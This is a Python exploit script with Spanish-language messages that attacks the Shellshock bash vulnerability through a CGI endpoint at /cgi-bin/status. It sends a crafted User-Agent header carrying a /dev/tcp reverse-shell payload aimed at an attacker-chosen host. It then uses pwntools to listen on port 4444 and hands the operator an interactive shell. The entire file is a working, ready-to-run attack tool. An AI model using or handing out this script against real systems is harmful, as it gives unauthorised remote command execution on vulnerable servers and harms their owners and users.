#!/usr/bin/python3

import sys, signal, requests, threading, argparse
from pwn import *

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl+C
signal.signal(signal.SIGINT, def_handler)

lport = 4444

def shellshock_attack(target_ip, target_port, lhost):
    time.sleep(1)

    main_url = f"http://{target_ip}:{target_port}/cgi-bin/status"

    headers = {'User-Agent': "() { :; }; /bin/bash -c '/bin/bash -i >& /dev/tcp/%s/4444 0>&1'" % lhost}

    try:
        r = requests.get(main_url, headers=headers, timeout=5)
    except requests.exceptions.RequestException:
        pass


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description="ShellShock Attack - Cyb3rPh4nt0n", add_help=True)

    parser.add_argument("-d", "--IPAddress", required=True, help="Dirección IP del objetivo (Obligatorio)")
    parser.add_argument("-p", "--port", required=False, default=80, help="Puerto objetivo (Por defecto: 80)")
    parser.add_argument("-l", "--lhost", required=True, help="Dirección IP para recibir la shell (Obligatorio)")

    args = parser.parse_args()

    print(f"\n[+] Objetivo configurado -> IP: {args.IPAddress} | Puerto: {args.port}")
    print(f"[+] Escucha configurada -> LHOST: {args.lhost} | LPORT: {lport}")

    try:
        server = listen(lport, timeout=30)
    except Exception as e:
        log.error(f"No se pudo abrir el puerto {lport}: {str(e)}")
        sys.exit(1)

    threading.Thread(target=shellshock_attack, args=(args.IPAddress, args.port, args.lhost), daemon=True).start()

    log.info("Esperando conexión de la reverse shell...")
    shell = server.wait_for_connection()

    if shell.sock is None:
        log.failure("\n[!] No se pudo establecer la conexión.")
        sys.exit(1)
    else:
        log.success("¡Shell recibida con éxito!")
        shell.interactive()